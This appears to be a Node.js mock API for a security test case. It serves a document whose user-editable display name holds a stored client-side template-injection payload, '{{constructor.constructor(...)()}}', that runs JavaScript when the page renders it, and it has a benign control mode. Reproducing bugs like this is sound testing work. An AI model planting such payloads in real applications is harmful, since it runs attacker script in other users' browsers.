// Fake API for this case. Run with `node api.mjs`.
//
//   http://localhost:3003/api/doc.json     the document, as the badge fetches it
//   http://localhost:3003/api/task.json    the task lookup the chip waits on
//
// The data already holds the attacker's value, as if it had been saved through an ordinary text
// field. Each route answers with the latency that endpoint would have in a deployed app.
import {createServer} from 'node:http';

// BENIGN=1 serves an ordinary name instead: the same pages render it and nothing runs.
const PAYLOAD = process.env.BENIGN
  ? 'Mallory'
  : "{{constructor.constructor('alert(document.domain)')()}}";

// The document. Mallory only edited their own display name.
const doc = {
  id: 'doc-1042',
  title: 'Q4 plan',
  name: PAYLOAD,
};

// The task the chip is showing.
const task = {id: 'task-7', docId: 'doc-1042'};

const routes = {
  '/api/doc.json': {body: doc, latency: 20},
  '/api/task.json': {body: task, latency: 180},
};

createServer((req, res) => {
  const url = new URL(req.url, 'http://localhost:3003');
  const headers = {'content-type': 'application/json', 'access-control-allow-origin': '*'};
  const route = routes[url.pathname];

  if (route) {
    setTimeout(() => {
      res.writeHead(200, headers);
      res.end(JSON.stringify(route.body));
    }, route.latency);
  } else {
    res.writeHead(404, headers);
    res.end('{}');
  }
}).listen(3003, () =>
  console.log(
    'API running on http://localhost:3003' +
      (process.env.BENIGN ? '  (BENIGN control: ordinary names)' : '  (stored payload)'),
  ),
);
